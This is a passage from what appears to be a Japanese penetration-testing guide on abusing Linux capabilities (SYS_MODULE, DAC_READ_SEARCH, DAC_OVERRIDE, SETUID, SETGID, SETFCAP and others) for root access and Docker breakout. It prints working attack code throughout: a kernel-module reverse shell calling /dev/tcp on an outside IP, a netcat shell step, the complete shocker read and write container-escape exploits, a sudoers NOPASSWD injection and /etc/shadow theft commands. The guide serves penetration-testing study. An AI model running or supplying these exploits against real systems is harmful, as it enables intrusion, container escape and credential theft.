Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

**プロセス**を一覧表示する（**ホスト**上で実行中）`ps -eaf`

1. **アーキテクチャ**を取得する `uname -m`
2. アーキテクチャに対応する**シェルコード**を見つける（[https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128)）
3. プロセスのメモリに**シェルコード**を**注入**するための**プログラム**を見つける（[https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c)）
4. プログラム内の**シェルコード**を**変更**し、**コンパイル**する `gcc inject.c -o inject`
5. **注入**して、**シェル**を取得します。`./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** を使うと、プロセスに**カーネルモジュールのロードとアンロード（`init_module(2)`、`finit_module(2)`、`delete_module(2)`システムコール）** が可能になり、カーネルの中核的な操作に直接アクセスできます。このケイパビリティには重大なセキュリティリスクがあります。モジュールのロードによってカーネルの動作が変更され、分離境界が破られるおそれがあるためです。<sup>[[6]](#references)[[14]](#references)</sup>
一般的な rootful Linux コンテナでは、これは**共有ホストカーネル**を対象とするため、直接的なブレイクアウトにつながります。モジュールのロードは名前空間に分離されていないため、このケイパビリティは初期ユーザー名前空間で有効になっている必要があります。gVisor、Kata、Hyper-V など、ユーザー空間カーネルまたは VM で分離するランタイムでは、アクセス可能なカーネル境界が異なります。モジュールのロードは、`modules_disabled`、カーネルロックダウン、署名の強制、seccomp、または LSM によって引き続きブロックされる場合があります。<sup>[[14]](#references)</sup>

**バイナリを使った例**

次の例では、バイナリ **`python`** にこのケイパビリティが付与されています。

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

デフォルトでは、**`modprobe`** コマンドは、依存関係リストとマップファイルを **`/lib/modules/$(uname -r)`** ディレクトリ内で確認します。\
これを悪用するため、偽の **lib/modules** フォルダーを作成します。

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

次に、**カーネルモジュールをコンパイルします（下に2つの例があります）。コンパイルしたモジュールを**このフォルダーにコピーします。

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

最後に、必要な Python コードを実行して、このカーネルモジュールをロードします。

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**バイナリを使った例 2**

次の例では、バイナリ **`kmod`** にこのケイパビリティが付与されています。

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

つまり、**`insmod`** コマンドを使ってカーネルモジュールを挿入できます。以下の例に従って、この権限を悪用し**リバースシェル**を取得します。

**環境を使った例（Dockerブレイクアウト）**

Dockerコンテナ内で有効になっているケーパビリティは、次のコマンドで確認できます。

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

上記の出力から、**SYS_MODULE**ケーパビリティが有効になっていることがわかります。<sup>[[14]](#references)</sup>

リバースシェルを実行する**カーネルモジュール**と、それを**コンパイル**するための**Makefile**を**作成**します。

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Makefile内の各make語の前にある空白文字は、スペースではなく**タブでなければなりません**!

`make`を実行してコンパイルします。

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

最後に、シェル内で`nc`を起動し、別のシェルから**モジュールを読み込む**と、ncプロセスでシェルを受け取れます。

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**この手法のコードは、「Abusing SYS_MODULE Capability」ラボからコピーしました。**[**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com)。<sup>[[1]](#references)</sup>

この手法の別の例は、[https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)にあります。

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html)は、プロセスが**ファイルの読み取り権限、およびディレクトリの読み取り・実行権限を回避する**ことを可能にします。また、`open_by_handle_at(2)`の使用も許可します。この関数は、有効なファイルハンドルを、同じマウント済みファイルシステムのマウント用ファイルディスクリプターを基準に解釈します。これによって、プロセスのマウント名前空間外にあるすべてのファイルが自動的に公開されるわけではありません。ファイルハンドルを使ったブレイクアウトにはさらに、ホスト上で有効なファイルシステム参照、有効または発見可能なハンドル、互換性のあるファイルシステムとストレージ構成が必要であり、ランタイムやLSMによる阻止がないことも条件となります。Dockerの歴史的な「Shocker」手法は、影響を受ける構成でそのような条件の組み合わせが成立することを示しました。分析は[こちら](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)をご覧ください。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**つまり、ファイルの読み取り権限チェックと、ディレクトリの読み取り・実行権限チェックを回避できます**。<sup>[[14]](#references)</sup>

このケーパビリティを持つ**カスタム実行ファイル**については、読み取るデータと呼び出し元に返すデータを調べてください。呼び出し元が指定した保護対象のパス名と接頭辞の長さを受け取り、その接頭辞全体のダイジェストを明らかにするファイル走査ヘルパーは、ファイル読み取りオラクルとして機能する可能性があります。先頭の`n-1`バイトを復元した後、長さ`n`に対するヘルパーのダイジェストと、次のバイトとして考えられる各値の候補ダイジェストを比較します。これは、暗号学的な衝突を見つけることや、特にMD5に依存するものではありません。長さを指定したクエリを繰り返し実行でき、決定論的なダイジェストが見えることに依存します。接頭辞を制御できない場合、ファイル全体のダイジェストだけでは同じ手法が成立するとは限りません。呼び出し元がヘルパーを実行できること、そのファイルのケーパビリティが有効になること、指定したパスにマウント名前空間内からアクセスできること、そして入出力の挙動が実際に存在することを確認してください。受動的な列挙中に、この動作を試すためだけに未知の特権ヘルパーを実行しないでください。

**バイナリを使った例**

バイナリは、自身の名前空間からアクセス可能なファイルを読み取れます。そのため、`tar`のようなファイルにこのケーパビリティがあれば、shadowファイルを読み取れます。

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**バイナリ2を使った例**

ここでは、**`python`** バイナリにこのケーパビリティがあるとします。ルートディレクトリのファイルを一覧表示するには、次のようにします。

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

ファイルを読み取るには、次のようにします。

```python
print(open("/etc/shadow", "r").read())
```

**環境での例（Dockerブレイクアウト）**

`capsh --print`を使うと、Dockerコンテナ内で有効になっているケーパビリティを確認できます。<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

上の出力では、**DAC_READ_SEARCH**ケーパビリティが有効になっていることがわかります。これはDACの読み取り・検索チェックを回避し、`open_by_handle_at(2)`を使用可能にします。ただし、それ自体がプロセスをデバッグするケーパビリティではありません。<sup>[[14]](#references)</sup>

次のエクスプロイトの仕組みは[https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)で確認できますが、簡単に言うと、**CAP_DAC_READ_SEARCH**は、アクセス権チェックなしでファイルシステムをたどることを可能にし、`open_by_handle_at(2)`を使用可能にします。関連する名前空間とマウントにアクセスできる場合、これによってほかのプロセスが開いたファイルを露出させる可能性があります。<sup>[[13]](#references)[[14]](#references)</sup>

ホスト上のファイルを読み取るためにこれらの権限を悪用する、元のエクスプロイトはこちらです。[http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c)》。以下は、読み取るファイルを最初の引数として渡し、結果をファイルに出力できる**改変版**です。<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> このエクスプロイトでは、ホスト上にマウントされた何かへのポインターを見つける必要があります。元のエクスプロイトではファイル /.dockerinit を使い、この改変版では /etc/hostname を使います。エクスプロイトが動作しない場合は、別のファイルを指定する必要があるかもしれません。ホスト上にマウントされているファイルを見つけるには、mountコマンドを実行してください。

![CAP SYS MODULE - CAP DAC READ SEARCH：エクスプロイトでは、ホスト上にマウントされた何かへのポインターを見つける必要があります。元のエクスプロイトではファイル /.dockerinit を使い、この改変版では...](<../../images/image (407) (1).png>)

**この手法のコードは、** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com)の「Abusing DAC_READ_SEARCH Capability」ラボからコピーしました。<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**このケーパビリティはファイルの読み取り・書き込み権限チェックと、ほとんどの実行権限チェックを回避します**。ただし、通常ファイルを実行するには、少なくとも1つの実行ビットが設定されている必要があります。また、読み取り専用マウント、不変属性、LSMによる拒否は回避できません。<sup>[[14]](#references)</sup>

特権グループへの所属によって読み取りまたは書き込みが可能になるファイルを探してください。有用な対象は、対象ファイルの所有者とモードビットによって異なります。<sup>[[14]](#references)</sup>

**バイナリを使った例**

この例ではvimにこのケーパビリティがあるため、_passwd_、_sudoers_、_shadow_ など、任意のファイルを変更できます。

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**バイナリ2を使った例**

この例では、**`python`** バイナリにこのケーパビリティがあるとします。pythonを使って任意のファイルを上書きできます。

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**環境とCAP_DAC_READ_SEARCHを使った例（Dockerブレイクアウト）**

`CAP_DAC_READ_SEARCH`は`open_by_handle_at(2)`を使用可能にしますが、書き込み権限チェックを**回避するものではありません**。解決済みのハンドルを通じて書き込むには、プロセスの実効ファイルシステムUID/GIDまたはACLによる書き込みアクセス権、あるいは`CAP_DAC_OVERRIDE`も必要です。さらに、ホストに関連するファイルシステム参照、サポート対象のファイルハンドル、書き込み可能なマウント、およびランタイム／LSMポリシーが、その操作を許可している必要があります。有効なケーパビリティと実行ユーザーを確認してください。どちらか一方のケーパビリティだけでは、ホスト上の書き込み可能な対象を証明できません。[capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html)と[open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html)を参照してください。<sup>[[14]](#references)[[26]](#references)</sup>

まず、ホスト上の任意のファイルを読み取るためにDAC_READ_SEARCHケーパビリティを**悪用する** [前のセクション](linux-capabilities.md#cap_dac_read_search)を読み、エクスプロイトを**コンパイル**してください。\
以下の歴史的なサンプルは、解決されたファイルを`O_RDWR`で開こうとします。これは、先述のファイルシステムと書き込み権限の条件が満たされた場合にのみ成功します。

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Dockerコンテナから脱出するには、ホスト上のファイル`/etc/shadow`と`/etc/passwd`を**ダウンロード**し、それらに**新しいユーザー**を**追加**して、**`shocker_write`** を使ってそれらを上書きします。その後、**ssh**で**アクセス**します。

**この手法のコードは、**「DAC_OVERRIDEケーパビリティの悪用」のラボからコピーされました。[**https://www.pentesteracademy.com**](https://www.pentesteracademy.com)。<sup>[[1]](#references)</sup>

## CAP_CHOWN

**このケーパビリティにより、プロセスはファイルの所有者を変更できます**。<sup>[[14]](#references)</sup>

**バイナリを使った例**

**`python`** バイナリにこのケーパビリティがあるとします。**`shadow`** などのファイルの所有者を変更し、その後、ほかの権限が許せば、得られたアクセス権を使ってファイルを変更できます。

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

このケーパビリティを持つ **`ruby`** バイナリの場合も同様です。

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**このケーパビリティは、権限の変更を含む多くのファイル操作で所有権チェックを回避します**。<sup>[[14]](#references)</sup>

**バイナリを使った例**

pythonにこのケーパビリティがあれば、shadowファイルの権限を変更し、**rootのパスワードを変更**して、権限を昇格できます。

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**このケーパビリティにより、カーネルが適用する資格情報およびケーパビリティの規則に従って、プロセスは実効ユーザーIDを変更できます**。<sup>[[14]](#references)</sup>

**バイナリを使った例**

pythonにこの**ケーパビリティ**があれば、それを簡単に悪用してrootへ権限を昇格できます。

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**別の方法：**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

実効`CAP_SETUID`を持つ**カスタム**実行ファイルでは、そのケーパビリティだけでシェルが得られると決めつけず、到達可能なコードパスを調べてください。[`printf`](https://man7.org/linux/man-pages/man3/printf.3.html)の*書式文字列*として渡される呼び出し元が制御可能なテキストは、プロセスメモリを露呈させたり変更したりする可能性があります。ただし、実際に権限を移行するには、脆弱な呼び出し、制御可能な入力、および`setuid(0)`の後に実行される処理が必要です。その処理が名前を指定して外部ヘルパーを起動する場合は、起動時の実効ユーザー、実際の`PATH`、および検索順で先にあるディレクトリが呼び出し元から書き込み可能かつ探索可能かを確認してください。ファイルケーパビリティが有効でない場合、`no_new_privs`が設定されている場合、信頼されたヘルパーのパスが固定されている場合、または該当する分岐に到達できない場合は、結果が変わります。バイナリまたは利用可能なソースをオフラインで確認してください。通常の調査中に、疑わしい特権付きヘルパーを実行しないでください。

## CAP_SETGID

**このケーパビリティにより、カーネルが適用する資格情報およびケーパビリティの規則に従って、プロセスは実効グループIDを変更できます**。<sup>[[14]](#references)</sup>

権限昇格のために**上書きできるファイルはたくさんあります。** [**ここからアイデアを得られます**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges)。

**バイナリを使った例**

この場合、任意のグループになりすませるため、グループが読み取り可能な興味深いファイルを探してください。

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

権限昇格のために（読み取りまたは書き込みによって）悪用できるファイルが見つかったら、次のようにして**興味深いグループになりすましたシェルを取得できます** ]。

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

この場合はshadowグループになりすましているため、`/etc/shadow`ファイルを読み取れます。

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>複合チェーン：CAP_SETGID + CAP_CHOWN

両方のケーパビリティを同じヘルパーで利用できる場合、実用的な手順は次のとおりです。

1. EGIDを`shadow`（または別の特権グループ）に切り替えます。
2. `/etc/shadow`に`chown`を使ってUIDを設定し、グループは`shadow`のままにします。
3. 対象のハッシュを読み取り、クラックするか、そこを足掛かりにします。

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

これにより、直接完全なroot権限を得る必要がなくなり、認証情報の使い回しを通じた横展開には通常これで十分です。

**docker**がインストールされている場合、**dockerグループ**に**なりすまして**これを悪用し、[**dockerソケット**と通信して権限を昇格できます](#writable-docker-socket)。

## CAP_SETFCAP

**このケーパビリティにより、プロセスはファイルケーパビリティを設定できます**。<sup>[[14]](#references)</sup>

**バイナリを使った例**

Pythonにこの**ケーパビリティ**があれば、非常に簡単に悪用してrootに権限昇格できます。

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> 新しく書き込まれたファイルケーパビリティセットは以前のセットを置き換えます。その後、新しいケーパビリティだけでヘルパーを実行すると、別のファイルを更新するための`CAP_SETFCAP`が保持されなくなる場合があります。<sup>[[14]](#references)[[25]](#references)</sup>

[SETUIDケーパビリティ](linux-capabilities.md#cap_setuid)を取得したら、そのセクションに進んで権限昇格の方法を確認してください。

**環境を使った例（Dockerブレイクアウト）**

Dockerの文書に記載されたデフォルトのケーパビリティセットには**CAP_SETFCAP**が含まれますが、実際のセットはランタイムの構成によって異なります。<sup>[[19]](#references)</sup>
次のようにしてプロセスのケーパビリティを確認できます。

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

このケーパビリティによりファイルケーパビリティを書き込めますが、それだけで現在のプロセスにそのケーパビリティが付与されたり、ファイル実行時に適用されるファイル、バウンディングセット、名前空間の規則が回避されたりするわけではありません。<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

ファイルの許可ケーパビリティはプロセスのケーパビリティバウンディングセットによって制限されます。また、ファイルのeffectiveビットは、ファイルの許可セットがプロセスの実効セットに引き上げられるかどうかを制御します。このため、ファイルにケーパビリティを追加しても、要求されたすべてのケーパビリティが実行時に自動的に使用可能になるわけではありません。<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html)は、`/dev/mem`、`/dev/kmem`、`/proc/kcore`へのアクセスや、`mmap_min_addr`の変更など、多数の機密性の高い操作を可能にします。`ioperm(2)`および`iopl(2)`システムコールへのアクセスや、各種ディスクコマンドも可能にします。`FIBMAP ioctl(2)`もこのケイパビリティによって有効になり、[過去](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html)に問題を引き起こしたことがあります。manページによると、これにより保持者は他のデバイスに対してデバイス固有のさまざまな操作も実行できます。<sup>[[14]](#references)</sup>

これは**権限昇格**や**Dockerコンテナからの脱出**に利用される可能性があります。<sup>[[14]](#references)</sup>

ケイパビリティだけでは、利用可能なインターフェースは公開されません。コンテナから脱出するには、さらにアクセス可能なホストデバイスまたはリソース、デバイスcgroupとファイルシステムの権限、そしてハードウェアとカーネルに固有の手法が必要です。厳格な`/dev/mem`の制限、カーネルロックダウン、仮想化、seccomp、LSMポリシーによって、一般的な経路は通常遮断されます。まず、ケイパビリティと公開範囲を確認してください。

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

`/dev/mem`が承認済みのインターフェースである場合、使い捨てのラボ環境では、その環境のハードウェアマップから選んだ範囲を読み取ってハッシュ化することで、境界を越えたノードメモリの漏えいを実証できます。

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
